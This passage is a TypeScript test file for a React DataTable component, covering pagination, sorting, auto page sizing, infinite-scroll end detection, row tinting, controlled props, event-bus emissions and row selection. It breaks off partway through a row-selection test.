import { describe, it, expect, vi } from 'vitest';
import { render, screen, fireEvent, act, within, renderHook } from '@testing-library/react';
import { stripColorFallbacks } from './testUtils/slicesBatch9c';
import { z } from 'zod';
import { DataTable, type Column } from '../components/DataTable/DataTable';
import { setTo } from '../theme/patchAlgebra';
import { compareValues } from '../components/DataTable/useTableSort';
import { useTableQuickFilter } from '../components/DataTable/useTableQuickFilter';
import { columnsToCsv } from '../components/DataTable/csvExport';
import { createPermissiveTableSchema } from '../components/DataTable/createPermissiveTableSchema';
import { aiBus } from '../eventBus/eventBus';
import { actAndSettle } from './testUtils/overlay';
import { axe } from './testUtils/axe';

interface TestItem {
  id: number;
  name: string;
}

const testData: TestItem[] = Array.from({ length: 50 }, (_, i) => ({
  id: i + 1,
  name: `Item ${i + 1}`,
}));

const testColumns: Column<TestItem>[] = [
  { key: 'id', title: 'ID', sortable: true },
  { key: 'name', title: 'Name', sortable: true },
];

describe('DataTable Virtualized Component', () => {
  it('renders paginated data correctly', async () => {
    render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);

    expect(screen.getByText('Item 1')).toBeInTheDocument();
    expect(screen.getByText('Showing 1 to 10 of 50 entries')).toBeInTheDocument();
    expect(await axe(document.body)).toHaveNoViolations();
  });

  it('navigates through pages using glyph buttons', async () => {
    render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);

    fireEvent.click(screen.getByLabelText('Next page'));
    expect(screen.getByText('Showing 11 to 20 of 50 entries')).toBeInTheDocument();
    // A mid-range page (Previous now enabled, Next still enabled, the live
    // region's own text updated) is a genuinely different DOM shape than
    // page 1 -- worth its own scan, not just the initial render's.
    expect(await axe(document.body)).toHaveNoViolations();

    fireEvent.click(screen.getByLabelText('Previous page'));
    expect(screen.getByText('Showing 1 to 10 of 50 entries')).toBeInTheDocument();
  });

  it('jumps directly to the first/last page via the First/Last glyph buttons (issue #485)', async () => {
    render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);

    // Both First and Previous start disabled on page 1.
    expect((screen.getByLabelText('First page') as HTMLButtonElement).disabled).toBe(true);
    expect((screen.getByLabelText('Previous page') as HTMLButtonElement).disabled).toBe(true);

    fireEvent.click(screen.getByLabelText('Last page'));
    expect(screen.getByText('Showing 41 to 50 of 50 entries')).toBeInTheDocument();
    // Both Next and Last are now disabled on the final page.
    expect((screen.getByLabelText('Next page') as HTMLButtonElement).disabled).toBe(true);
    expect((screen.getByLabelText('Last page') as HTMLButtonElement).disabled).toBe(true);
    expect(await axe(document.body)).toHaveNoViolations();

    fireEvent.click(screen.getByLabelText('First page'));
    expect(screen.getByText('Showing 1 to 10 of 50 entries')).toBeInTheDocument();
    expect((screen.getByLabelText('First page') as HTMLButtonElement).disabled).toBe(true);
    expect((screen.getByLabelText('Previous page') as HTMLButtonElement).disabled).toBe(true);
  });

  it('sorts columns on click', () => {
    render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);

    fireEvent.click(screen.getByText('Name'));
    expect(screen.getByText('Name')).toBeInTheDocument();
  });

  it('announces the new sort in the status live region, not only via aria-sort', () => {
    render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
    const status = () => screen.getByRole('status');
    expect(status().textContent).not.toMatch(/Sorted by/);

    fireEvent.click(screen.getByText('Name'));
    expect(status().textContent).toMatch(/Sorted by Name, ascending/);

    fireEvent.click(screen.getByText('Name'));
    expect(status().textContent).toMatch(/Sorted by Name, descending/);
  });

  it('applies a minHeight floor in auto height mode (default), so a collapsed flex ancestor still shows rows', () => {
    // Regression test: containerHeight="auto" (the default) fills its
    // parent via `flex: 1 1 0px` + `height: 100%`, which only resolves to
    // something nonzero when the immediate ancestor is itself a flex
    // column with a definite height (e.g. a Splitter.Panel). Nested
    // directly in a plain content wrapper (e.g. a bare TabStrip.Panel),
    // that flex chain has nothing to grow into and previously collapsed
    // to 0 — rows rendered correctly in the DOM, just clipped inside an
    // invisible 0-height scroll container. See DataTable.tsx's
    // AUTO_HEIGHT_FALLBACK_PX comment for the full mechanism.
    //
    // The floor lives on the outer wrapper only, not the scroll body
    // (bodyRef) — see the scroll body's own minHeight comment for why: the
    // scroll body used to carry this same floor, which meant it competed
    // for space independently of the pagination footer's own needs and
    // could push the footer outside the outer wrapper's visible bounds
    // whenever the floor was what actually sized the component (confirmed
    // via a real browser run). The scroll body is the one part that's
    // meant to shrink to absorb a tight allocation; the outer wrapper's
    // own floor is what guarantees the *whole* component (header, body,
    // footer together) still renders usefully when its ancestor gives it
    // nothing at all.
    const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
    const table = container.querySelector('table');
    const scrollBody = table?.parentElement as HTMLElement;
    const outerWrapper = scrollBody.parentElement as HTMLElement;
    expect(scrollBody.style.minHeight).toBe('0px');
    expect(outerWrapper.style.minHeight).not.toBe('0px');
    expect(outerWrapper.style.minHeight).not.toBe('');
  });

  it('never lets the pagination footer be pushed outside the outer wrapper, even when the auto-height floor is what sizes the component', () => {
    // Regression test for the bug the comment above describes concretely:
    // stub the outer wrapper down to exactly the AUTO_HEIGHT_FALLBACK_PX
    // floor (350px) — the scenario where the floor itself, not a generous
    // real ancestor, is what determines the component's rendered size —
    // and confirm the footer's own bottom edge never extends past the
    // wrapper's. jsdom doesn't run real flex layout, so this asserts the
    // CSS contract directly (scroll body has no competing floor of its
    // own; footer and bulk-bar both keep `flex: '0 0 auto'`, i.e. never
    // shrink) rather than measured pixel geometry — the same "assert the
    // CSS a real browser will resolve" approach the rest of this file's
    // height-related tests already use.
    const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
    const table = container.querySelector('table');
    const scrollBody = table?.parentElement as HTMLElement;
    const footer = scrollBody.nextElementSibling as HTMLElement;
    expect(scrollBody.style.flex).toBe('1 1 0px');
    expect(scrollBody.style.minHeight).toBe('0px');
    expect(footer.style.flex).toBe('0 0 auto');
  });

  it('leaves minHeight unset (0) when a fixed containerHeight is given', () => {
    // The floor is specifically an auto-mode safety net — an explicit
    // pixel height already guarantees visibility on its own, and forcing
    // a floor here would fight a deliberately small containerHeight.
    const { container } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} containerHeight={500} />);
    const table = container.querySelector('table');
    const scrollBody = table?.parentElement as HTMLElement;
    expect(scrollBody.style.minHeight).toBe('0px');
  });

  describe('defaultPageSize="auto" (issue #364)', () => {
    // jsdom has no ResizeObserver/layout engine, so `observedHeight` never
    // reports a real measurement here -- exactly the same limitation the
    // `containerHeight="auto"` tests above already document and work
    // around, by asserting the deterministic fallback computation
    // (AUTO_HEIGHT_FALLBACK_PX / itemHeight) rather than a real measured
    // pixel value. That fallback is itself real, load-bearing behavior
    // (it's what a consumer's very first render shows before the
    // ResizeObserver's first real report arrives), not just a test
    // convenience -- worth asserting directly regardless.
    it('falls back to Math.floor((AUTO_HEIGHT_FALLBACK_PX - headerHeight) / itemHeight) before any real measurement arrives', () => {
      // Default itemHeight (md density) is 44; md's own header
      // height (DENSITY_HEADER_HEIGHT_PX.md) is 45 (21px text line plus
      // 2 x the 12px selection-column header padding that really sizes the
      // header row, 42.5px rendered on main too) -- the sticky
      // <thead> is a normal-flow child of the same measured box, so its
      // own space has to come out of the total before dividing by
      // itemHeight, or the page overcounts by one whole row (a real,
      // previously-shipped bug: a live scrollbar despite "Auto" claiming
      // an exact fit -- see DENSITY_HEADER_HEIGHT_PX's own comment).
      // Math.floor((350 - 45) / 44) = 6.
      render(<DataTable data={testData} columns={testColumns} defaultPageSize="auto" />);
      expect(screen.getByText('Showing 1 to 6 of 50 entries')).toBeInTheDocument();
    });

    it('respects an explicit itemHeight in the same fallback computation', () => {
      // Math.floor((350 - 45) / 35) = 8.
      render(<DataTable data={testData} columns={testColumns} defaultPageSize="auto" itemHeight={35} />);
      expect(screen.getByText('Showing 1 to 8 of 50 entries')).toBeInTheDocument();
    });

    it('shows the page-size dropdown with "Auto" selected, not hidden (issue #419)', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize="auto" />);
      const dropdown = screen.getByLabelText('Rows per page') as HTMLSelectElement;
      expect(dropdown).toBeInTheDocument();
      expect(dropdown.value).toBe('auto');
      expect(screen.getByRole('option', { name: 'Auto' })).toBeInTheDocument();
      expect(screen.getByLabelText('Next page')).toBeInTheDocument();
    });
  });

  describe('page-size dropdown "Auto" option (issue #419)', () => {
    it('defaults to "auto" when defaultPageSize is omitted entirely', () => {
      // Math.floor((AUTO_HEIGHT_FALLBACK_PX - headerHeight) / itemHeight) =
      // Math.floor((350 - 45) / 44) = 6, same fallback computation as the
      // describe block above -- proving the *default* (no defaultPageSize
      // prop at all) is now 'auto', not the old fixed 10.
      render(<DataTable data={testData} columns={testColumns} />);
      expect(screen.getByText('Showing 1 to 6 of 50 entries')).toBeInTheDocument();
      expect((screen.getByLabelText('Rows per page') as HTMLSelectElement).value).toBe('auto');
    });

    it('switches a fixed-size table into auto mode live, resetting to page 1', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      fireEvent.click(screen.getByLabelText('Next page'));
      expect(screen.getByText('Showing 11 to 20 of 50 entries')).toBeInTheDocument();

      fireEvent.change(screen.getByLabelText('Rows per page'), { target: { value: 'auto' } });
      // Back to page 1, now sized via the auto fallback computation (6 rows).
      expect(screen.getByText('Showing 1 to 6 of 50 entries')).toBeInTheDocument();
      expect((screen.getByLabelText('Rows per page') as HTMLSelectElement).value).toBe('auto');
    });

    it('switches an auto-sized table into a fixed size live, resetting to page 1', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize="auto" />);
      fireEvent.change(screen.getByLabelText('Rows per page'), { target: { value: '25' } });
      expect(screen.getByText('Showing 1 to 25 of 50 entries')).toBeInTheDocument();
      expect((screen.getByLabelText('Rows per page') as HTMLSelectElement).value).toBe('25');
    });

    it('emits datatable:paginated with the correct pageSize immediately after switching to auto, not a stale value', () => {
      // Regression guard for the exact race pageSizeRef's own comment
      // documents: goToPage's onPageChange runs synchronously inside the
      // same change event, before React's async state update would
      // otherwise reach a closure -- pageSizeRef has to be written
      // synchronously first, same as the pre-existing numeric branch.
      const handler = vi.fn();
      const unsub = aiBus.on('datatable:paginated', handler);
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);

      fireEvent.change(screen.getByLabelText('Rows per page'), { target: { value: 'auto' } });

      expect(handler).toHaveBeenCalledWith(expect.objectContaining({ pageSize: 6 }));
      unsub();
    });
  });

  describe('onEndReached (issue #365)', () => {
    // itemHeight=44 (default), containerHeight=200 -> visibleCount =
    // ceil(200/44) + 4 = 9, matching this file's own established
    // virtualization-math test conventions elsewhere. 30-row dataset,
    // default endReachedThreshold=10.
    const scrollBodyOf = (container: HTMLElement): HTMLElement =>
      (container.querySelector('table')?.parentElement) as HTMLElement;

    it('fires once the virtualization window comes within endReachedThreshold rows of the end, not before', async () => {
      const onEndReached = vi.fn();
      const { container } = render(
        <DataTable
          data={testData.slice(0, 30)}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          onEndReached={onEndReached}
        />
      );
      const scrollBody = scrollBodyOf(container);

      // At the top: endIndex (9) is nowhere near totalItems - threshold (20).
      expect(onEndReached).not.toHaveBeenCalled();

      // Scroll far enough that endIndex reaches 20 (startIndex 11 + visibleCount 9).
      fireEvent.scroll(scrollBody, { target: { scrollTop: 600 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });

      expect(onEndReached).toHaveBeenCalledTimes(1);
    });

    it('does not refire on further scrolling within the same loaded data', async () => {
      const onEndReached = vi.fn();
      const { container } = render(
        <DataTable
          data={testData.slice(0, 30)}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          onEndReached={onEndReached}
        />
      );
      const scrollBody = scrollBodyOf(container);

      fireEvent.scroll(scrollBody, { target: { scrollTop: 600 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });
      expect(onEndReached).toHaveBeenCalledTimes(1);

      // Scroll further still -- still the same 30-row dataset.
      fireEvent.scroll(scrollBody, { target: { scrollTop: 700 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });
      expect(onEndReached).toHaveBeenCalledTimes(1);
    });

    it('re-arms after data grows, firing again once the new end is approached', async () => {
      const onEndReached = vi.fn();
      const { container, rerender } = render(
        <DataTable
          data={testData.slice(0, 30)}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          onEndReached={onEndReached}
        />
      );
      const scrollBody = scrollBodyOf(container);

      fireEvent.scroll(scrollBody, { target: { scrollTop: 600 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });
      expect(onEndReached).toHaveBeenCalledTimes(1);

      // "Loaded more data" -- data grows to 40 rows. Not yet near the NEW
      // end (scrollTop is unchanged), so this alone shouldn't refire.
      rerender(
        <DataTable
          data={testData.slice(0, 40)}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          onEndReached={onEndReached}
        />
      );
      expect(onEndReached).toHaveBeenCalledTimes(1);

      // Scroll near the new end (totalItems=40, threshold=10 -> endIndex >= 30).
      fireEvent.scroll(scrollBody, { target: { scrollTop: 1050 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });
      expect(onEndReached).toHaveBeenCalledTimes(2);
    });

    // Regression for a real, Gemini-caught edge case: if totalItems shrinks
    // (a filter narrowing the result set, e.g.) and later grows BACK to the
    // exact same count it had already fired for, the fired-for ref used to
    // stay pinned at that count and silently skip the re-fire a genuinely
    // new pass through it deserves.
    it('re-arms after data shrinks then grows back to the SAME count it already fired for', async () => {
      const onEndReached = vi.fn();
      const { container, rerender } = render(
        <DataTable
          data={testData.slice(0, 30)}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          onEndReached={onEndReached}
        />
      );
      const scrollBody = scrollBodyOf(container);

      fireEvent.scroll(scrollBody, { target: { scrollTop: 600 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });
      expect(onEndReached).toHaveBeenCalledTimes(1);

      // Scroll back to the top before shrinking, so the shrink itself
      // isn't ALSO already past its own (smaller) threshold -- keeps this
      // test isolated to just the regrow-re-arm behavior.
      fireEvent.scroll(scrollBody, { target: { scrollTop: 0 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });

      // Shrinks to 20 rows (a filter narrowing the result set, e.g.).
      rerender(
        <DataTable
          data={testData.slice(0, 20)}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          onEndReached={onEndReached}
        />
      );
      expect(onEndReached).toHaveBeenCalledTimes(1);

      // Grows back to the ORIGINAL 30 -- the exact count that already fired.
      rerender(
        <DataTable
          data={testData.slice(0, 30)}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          onEndReached={onEndReached}
        />
      );
      expect(onEndReached).toHaveBeenCalledTimes(1); // not yet -- still scrolled near the top

      // The exact same scroll position that already fired once before.
      fireEvent.scroll(scrollBody, { target: { scrollTop: 600 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });
      expect(onEndReached).toHaveBeenCalledTimes(2);
    });

    it('never fires when pagination is true (the default) -- a paginated table has a complete, known page, not a reason to load more', async () => {
      const onEndReached = vi.fn();
      const { container } = render(
        <DataTable
          data={testData.slice(0, 30)}
          columns={testColumns}
          defaultPageSize={5}
          containerHeight={200}
          onEndReached={onEndReached}
        />
      );
      const scrollBody = scrollBodyOf(container);
      fireEvent.scroll(scrollBody, { target: { scrollTop: 600 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });
      expect(onEndReached).not.toHaveBeenCalled();
    });

    it('also emits datatable:end_reached with the current loaded count', async () => {
      const handler = vi.fn();
      const unsub = aiBus.on('datatable:end_reached', handler);
      const { container } = render(
        <DataTable
          id="infinite-table"
          data={testData.slice(0, 30)}
          columns={testColumns}
          pagination={false}
          containerHeight={200}
          onEndReached={() => {}}
        />
      );
      const scrollBody = scrollBodyOf(container);
      fireEvent.scroll(scrollBody, { target: { scrollTop: 600 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });
      expect(handler).toHaveBeenCalledWith({ id: 'infinite-table', loadedCount: 30 });
      unsub();
    });

    // Regression for a real bug found via real-browser (not jsdom) testing:
    // the bus emit used to sit behind the SAME `!onEndReached` guard as the
    // prop callback, so a bus-only listener with no onEndReached prop at
    // all never saw the event -- unlike every other datatable:* event
    // (datatable:sorted/filtered/paginated all fire unconditionally,
    // independent of whether the matching onSortChange/onQuickFilterChange/
    // onPageChange prop exists). Confirmed live in the demo: scrolling the
    // real 250-row continuous-scroll table to its bottom produced no
    // `datatable:end_reached` log entry at all once the temporary
    // onEndReached prop used for manual verification was reverted.
    it('emits datatable:end_reached even when no onEndReached prop is given at all', async () => {
      const handler = vi.fn();
      const unsub = aiBus.on('datatable:end_reached', handler);
      const { container } = render(
        <DataTable id="bus-only-table" data={testData.slice(0, 30)} columns={testColumns} pagination={false} containerHeight={200} />
      );
      const scrollBody = scrollBodyOf(container);
      fireEvent.scroll(scrollBody, { target: { scrollTop: 600 } });
      await act(async () => {
        await new Promise(resolve => requestAnimationFrame(resolve));
      });
      expect(handler).toHaveBeenCalledWith({ id: 'bus-only-table', loadedCount: 30 });
      unsub();
    });
  });

  it('regression: does not silently jump back to a stale page after data shrinks then grows again', () => {
    // Reproduces the bug: navigate to a later page, have the parent shrink
    // `data` (e.g. a search/filter above the table), which correctly
    // clamps the *displayed* page — then have the parent restore the
    // original data. Without syncing `currentPage` itself (not just the
    // derived display value) back when totalPages changes, the table used
    // to jump straight back to the stale page instead of staying on the
    // page the user was actually looking at.
    const { rerender } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);

    for (let i = 0; i < 4; i++) fireEvent.click(screen.getByLabelText('Next page'));
    expect(screen.getByText('5 / 5')).toBeInTheDocument();

    const filtered = testData.slice(0, 5);
    rerender(<DataTable data={filtered} columns={testColumns} defaultPageSize={10} />);
    expect(screen.getByText('1 / 1')).toBeInTheDocument();
    expect((screen.getByLabelText('Previous page') as HTMLButtonElement).disabled).toBe(true);

    rerender(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
    expect(screen.getByText('1 / 5')).toBeInTheDocument();
    expect(screen.getByText('Showing 1 to 10 of 50 entries')).toBeInTheDocument();
  });

  it('tints a flagged row with its subtheme background and dashed border', () => {
    render(
      <DataTable
        data={testData}
        columns={testColumns}
        defaultPageSize={10}
        rowSubtheme={(record: TestItem) => (record.id === 1 ? 'error' : undefined)}
      />
    );

    const flaggedRow = screen.getByText('Item 1').closest('tr') as HTMLElement;
    expect(flaggedRow.style.backgroundColor).toBe('var(--ai-color-error-bg)');
    expect(flaggedRow.style.borderBottom).toBe('thin dashed var(--ai-color-error-border)');

    const plainRow = screen.getByText('Item 2').closest('tr') as HTMLElement;
    expect(plainRow.style.backgroundColor).not.toBe('var(--ai-color-error-bg)');
  });

  it('suppresses the flagged-row border when overrides disable table borders', () => {
    render(
      <DataTable
        data={testData}
        columns={testColumns}
        defaultPageSize={10}
        overrides={{ rowLines: setTo({ line: 'none' }), columnLines: setTo({ line: 'none' }) }}
        rowSubtheme={(record: TestItem) => (record.id === 1 ? 'error' : undefined)}
      />
    );

    const flaggedRow = screen.getByText('Item 1').closest('tr') as HTMLElement;
    // Still tinted...
    expect(flaggedRow.style.backgroundColor).toBe('var(--ai-color-error-bg)');
    // ...but the dashed border a 'none' borderStyle should suppress is gone.
    // (jsdom normalizes the `border-bottom: none` shorthand rather than
    // echoing the literal string back, so check the longhand style instead.)
    expect(getComputedStyle(flaggedRow).borderBottomStyle).toBe('none');
  });

  it('accepts a custom Partial<SubthemeColors> slice from rowSubtheme, applying only the fields it sets', () => {
    render(
      <DataTable
        data={testData}
        columns={testColumns}
        defaultPageSize={10}
        rowSubtheme={(record: TestItem) => (record.id === 1 ? { background: 'rebeccapurple' } : undefined)}
      />
    );

    const flaggedRow = screen.getByText('Item 1').closest('tr') as HTMLElement;
    expect(flaggedRow.style.backgroundColor).toBe('rebeccapurple');
    // border/color weren't set in the slice, so they fall back to the
    // row's normal unflagged appearance rather than to any preset.
    expect(stripColorFallbacks(flaggedRow.style.borderBottom)).toBe('var(--ai-table-row-border, thin solid var(--ai-color-border))');

    const flaggedCell = screen.getByText('Item 1');
    expect(stripColorFallbacks(flaggedCell.style.color)).toBe('var(--ai-color-text)');
  });

  it('does not let a stale in-flight scroll frame stomp the reset when sorting mid-scroll', async () => {
    const { container } = render(
      <DataTable data={testData} columns={testColumns} defaultPageSize={50} containerHeight={200} />
    );
    const table = container.querySelector('table');
    const scrollBody = table?.parentElement as HTMLElement;

    // Scroll far down — schedules a throttled rAF that hasn't fired yet...
    fireEvent.scroll(scrollBody, { target: { scrollTop: 800 } });
    // ...then immediately sort, before that frame gets a chance to fire.
    // Without cancelling the in-flight frame, it would later reapply the
    // stale 800 offset on top of the sort's scroll reset.
    fireEvent.click(screen.getByText('ID'));

    // Let the (should-be-cancelled) frame resolve.
    await new Promise(resolve => requestAnimationFrame(resolve));

    expect(screen.getByText('Item 1')).toBeInTheDocument();
  });

  it('sorts NaN numeric values to the end instead of an unspecified position', () => {
    interface ScoredItem {
      id: number;
      name: string;
      score: number;
    }
    const nanData: ScoredItem[] = [
      { id: 1, name: 'Alpha', score: 50 },
      { id: 2, name: 'Beta', score: NaN },
      { id: 3, name: 'Gamma', score: 10 },
    ];
    const scoredColumns: Column<ScoredItem>[] = [
      { key: 'name', title: 'Name', sortable: true },
      { key: 'score', title: 'Score', sortable: true },
    ];

    render(<DataTable data={nanData} columns={scoredColumns} defaultPageSize={10} />);
    fireEvent.click(screen.getByText('Score')); // ascending

    const dataRows = screen.getAllByRole('row').slice(1); // drop the header row
    const order = dataRows.map(row => (row.textContent?.includes('Gamma') ? 'Gamma' : row.textContent?.includes('Alpha') ? 'Alpha' : 'Beta'));
    expect(order).toEqual(['Gamma', 'Alpha', 'Beta']);
  });

  it('emits datatable:sorted with the resolved sortBy array, cycling asc -> desc -> unsorted', () => {
    const sortedFn = vi.fn();
    const unsub = aiBus.on('datatable:sorted', sortedFn);

    render(<DataTable id="my-table" data={testData} columns={testColumns} defaultPageSize={10} />);

    fireEvent.click(screen.getByText('Name'));
    expect(sortedFn).toHaveBeenLastCalledWith({ id: 'my-table', sortBy: [{ key: 'name', direction: 'asc' }] });

    fireEvent.click(screen.getByText('Name'));
    expect(sortedFn).toHaveBeenLastCalledWith({ id: 'my-table', sortBy: [{ key: 'name', direction: 'desc' }] });

    fireEvent.click(screen.getByText('Name'));
    expect(sortedFn).toHaveBeenLastCalledWith({ id: 'my-table', sortBy: [] });

    unsub();
  });

  it('emits datatable:paginated from Prev/Next and the page-size select', () => {
    const paginatedFn = vi.fn();
    const unsub = aiBus.on('datatable:paginated', paginatedFn);

    render(<DataTable id="my-table" data={testData} columns={testColumns} defaultPageSize={10} />);

    fireEvent.click(screen.getByLabelText('Next page'));
    expect(paginatedFn).toHaveBeenLastCalledWith({ id: 'my-table', page: 2, pageSize: 10 });

    fireEvent.click(screen.getByLabelText('Previous page'));
    expect(paginatedFn).toHaveBeenLastCalledWith({ id: 'my-table', page: 1, pageSize: 10 });

    fireEvent.change(screen.getByDisplayValue('10 per page'), { target: { value: '25' } });
    expect(paginatedFn).toHaveBeenLastCalledWith({ id: 'my-table', page: 1, pageSize: 25 });

    unsub();
  });

  it('supports a controlled sortBy, calling onSortChange instead of managing its own state', () => {
    const onSortChange = vi.fn();
    const { rerender } = render(
      <DataTable data={testData} columns={testColumns} defaultPageSize={10} sortBy={[{ key: 'id', direction: 'asc' }]} onSortChange={onSortChange} />
    );

    // The header already reflects the controlled sort (ascending).
    expect(screen.getByText('▲')).toBeInTheDocument();

    // Clicking cycles asc -> desc, but since this is controlled, the
    // component doesn't apply that itself — it only reports it upward.
    fireEvent.click(screen.getByText('ID'));
    expect(onSortChange).toHaveBeenLastCalledWith([{ key: 'id', direction: 'desc' }]);
    expect(screen.getByText('▲')).toBeInTheDocument();

    // Once the parent actually updates the controlled props, the
    // component reflects that new state.
    rerender(
      <DataTable data={testData} columns={testColumns} defaultPageSize={10} sortBy={[{ key: 'id', direction: 'desc' }]} onSortChange={onSortChange} />
    );
    expect(screen.getByText('▼')).toBeInTheDocument();
  });

  it('supports a controlled page, calling onPageChange instead of managing its own state', () => {
    const onPageChange = vi.fn();
    const { rerender } = render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} page={2} onPageChange={onPageChange} />);

    expect(screen.getByText('Showing 11 to 20 of 50 entries')).toBeInTheDocument();

    fireEvent.click(screen.getByLabelText('Next page'));
    expect(onPageChange).toHaveBeenLastCalledWith(3);
    // Still on page 2 — the parent hasn't re-rendered with the new page yet.
    expect(screen.getByText('Showing 11 to 20 of 50 entries')).toBeInTheDocument();

    rerender(<DataTable data={testData} columns={testColumns} defaultPageSize={10} page={3} onPageChange={onPageChange} />);
    expect(screen.getByText('Showing 21 to 30 of 50 entries')).toBeInTheDocument();
  });

  it('resolves a computed column via accessorFn and passes value/row/index as one object to render', () => {
    const renderSpy = vi.fn((ctx: { value: unknown; row: TestItem; index: number }) => <>{ctx.value as string}</>);
    const computedColumns: Column<TestItem>[] = [
      { key: 'id', title: 'ID', sortable: true },
      { key: 'upper', title: 'Upper', accessorFn: r => r.name.toUpperCase(), render: renderSpy },
    ];

    render(<DataTable data={testData} columns={computedColumns} defaultPageSize={10} />);

    expect(screen.getByText('ITEM 1')).toBeInTheDocument();
    expect(renderSpy).toHaveBeenCalledWith({ value: 'ITEM 1', row: testData[0], index: 0 });
  });

  it('sorts by a computed accessorFn column instead of a direct property read', () => {
    interface ScoredItem {
      id: number;
      first: string;
      last: string;
    }
    const people: ScoredItem[] = [
      { id: 1, first: 'Charlie', last: 'Zulu' },
      { id: 2, first: 'Alice', last: 'Yankee' },
      { id: 3, first: 'Bob', last: 'Xray' },
    ];
    const nameColumns: Column<ScoredItem>[] = [
      { key: 'fullName', title: 'Full Name', sortable: true, accessorFn: r => `${r.first} ${r.last}` },
    ];

    render(<DataTable data={people} columns={nameColumns} defaultPageSize={10} />);
    fireEvent.click(screen.getByText('Full Name'));

    const dataRows = screen.getAllByRole('row').slice(1);
    expect(dataRows.map(row => row.textContent)).toEqual(['Alice Yankee', 'Bob Xray', 'Charlie Zulu']);
  });

  it('virtualizes across the full dataset instead of the current page when pagination is disabled', async () => {
    const { container } = render(<DataTable data={testData} columns={testColumns} pagination={false} containerHeight={200} itemHeight={44} />);

    // No pagination footer at all in this mode.
    expect(screen.queryByLabelText('Next page')).not.toBeInTheDocument();
    expect(screen.queryByText(/Showing/)).not.toBeInTheDocument();

    const table = container.querySelector('table');
    const scrollBody = table?.parentElement as HTMLElement;
    // The scroll handler throttles to one setScrollTop per animation frame
    // (see DataTable.tsx's own comment on why) — that frame's state update
    // needs to be inside act() itself, not just awaited afterward, or React
    // logs an "update not wrapped in act" warning even though the assertion
    // below is otherwise correct.
    fireEvent.scroll(scrollBody, { target: { scrollTop: 50 * 44 } });
    await act(async () => {
      await new Promise(resolve => requestAnimationFrame(resolve));
    });

    expect(screen.getByText('Item 50')).toBeInTheDocument();
  });

  it('emits datatable:row_clicked and calls onRowClick, showing a pointer cursor only when onRowClick is given', () => {
    const rowClickedFn = vi.fn();
    const onRowClick = vi.fn();
    const unsub = aiBus.on('datatable:row_clicked', rowClickedFn);

    const { rerender } = render(<DataTable id="my-table" data={testData} columns={testColumns} defaultPageSize={10} />);
    const plainRow = screen.getByText('Item 1').closest('tr') as HTMLElement;
    expect(plainRow.style.cursor).toBe('');
    fireEvent.click(plainRow);
    expect(rowClickedFn).toHaveBeenLastCalledWith({ id: 'my-table', index: 0 });
    expect(onRowClick).not.toHaveBeenCalled();

    rerender(<DataTable id="my-table" data={testData} columns={testColumns} defaultPageSize={10} onRowClick={onRowClick} />);
    const clickableRow = screen.getByText('Item 1').closest('tr') as HTMLElement;
    expect(clickableRow.style.cursor).toBe('pointer');
    fireEvent.click(clickableRow);
    expect(onRowClick).toHaveBeenCalledWith(testData[0], 0);
    expect(rowClickedFn).toHaveBeenLastCalledWith({ id: 'my-table', index: 0 });

    unsub();
  });

  describe('row selection', () => {
    it('renders no selection checkboxes when selectable is false (the default)', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} />);
      expect(screen.queryAllByRole('checkbox')).toHaveLength(0);
    });

    it('selects a row via its checkbox and calls onSelectionChange', () => {
      const onSelectionChange = vi.fn();
      render(
        <DataTable
          data={testData}
          columns={testColumns}
          defaultPageSize={10}
          rowKey={r => r.id}
          selectable
          onSelectionChange={onSelectionChange}
        />
      );
      fireEvent.click(screen.getByLabelText('Select row 1'));
      expect(onSelectionChange).toHaveBeenCalledWith(['1']);
    });

    it('clicking a row checkbox does not also trigger onRowClick', () => {
      const onRowClick = vi.fn();
      render(
        <DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable onRowClick={onRowClick} />
      );
      fireEvent.click(screen.getByLabelText('Select row 1'));
      expect(onRowClick).not.toHaveBeenCalled();
    });

    it('the header checkbox reflects unchecked/indeterminate/checked for the current page only', () => {
      render(<DataTable data={testData} columns={testColumns} defaultPageSize={10} rowKey={r => r.id} selectable />);
      const headerCheckbox = screen.getByLabelText('Select all rows on this page');
      expect(headerCheckbox).toHaveAttribute('aria-checked', 'false');

      fireEvent.click(screen.getByLabelText('Select row 1'));
      expect(headerCheckbox).toHaveAttribute('aria-checked', 'mixed');

      for (let i = 1; i <= 10; i++) {
        fireEvent.click(screen.getByLabelText(`Select row ${i}`));
      }
      // Row 1 was already selected -- clicking it again above toggled it off, so re-select it.
      fireEvent.click(screen.getByLabelText('Select row 1'));
